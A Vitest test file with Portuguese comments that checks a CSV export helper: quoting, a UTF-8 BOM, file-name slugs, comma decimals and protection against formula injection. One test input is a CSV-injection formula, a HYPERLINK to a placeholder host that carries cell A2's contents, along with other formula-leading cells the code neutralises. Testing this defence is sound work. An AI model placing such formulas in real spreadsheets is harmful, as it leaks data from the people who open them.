import { describe, expect, it } from 'vitest';
import { nomeDeArquivo, textoCsv, valorPlanilha } from './planilha';

describe('planilha CSV', () => {
  it('separa por ";", protege aspas e quebras e começa com a marca de UTF-8', () => {
    const csv = textoCsv([
      ['Item', 'Qtd'],
      ['Capinha "Anti Impacto"; preta', 3],
      [null, 0],
    ]);
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(csv.slice(1)).toBe('Item;Qtd\r\n"Capinha ""Anti Impacto""; preta";3\r\n;0\r\n');
  });

  it('texto que começa como fórmula ganha apóstrofo; números continuam números', () => {
    const csv = textoCsv([
      ['=HYPERLINK("http://site/?"&A2;"ver")', '+55 11 9999', '-ABC', '@SOMA(A1)'],
      ['\t=1+1', '\r=1+1', 'Capinha = preta', valorPlanilha(-1250)],
      ['-12,50', '-3', -3, 0],
    ]);
    expect(csv.slice(1)).toBe(
      `"'=HYPERLINK(""http://site/?""&A2;""ver"")";'+55 11 9999;'-ABC;'@SOMA(A1)\r\n` +
        // O CR dentro do campo obriga as aspas; o apóstrofo vem antes dele.
        `'\t=1+1;"'\r=1+1";Capinha = preta;-12,50\r\n` +
        '-12,50;-3;-3;0\r\n',
    );
  });

  it('nome de arquivo sem acentos nem símbolos', () => {
    expect(nomeDeArquivo('Relatório — Vendas por dia (março)')).toBe(
      'relatorio-vendas-por-dia-marco',
    );
  });

  it('valores com vírgula decimal, como o Excel em português espera', () => {
    expect(valorPlanilha(123450)).toBe('1234,50');
    expect(valorPlanilha(5)).toBe('0,05');
    expect(valorPlanilha(-2400)).toBe('-24,00');
  });
});
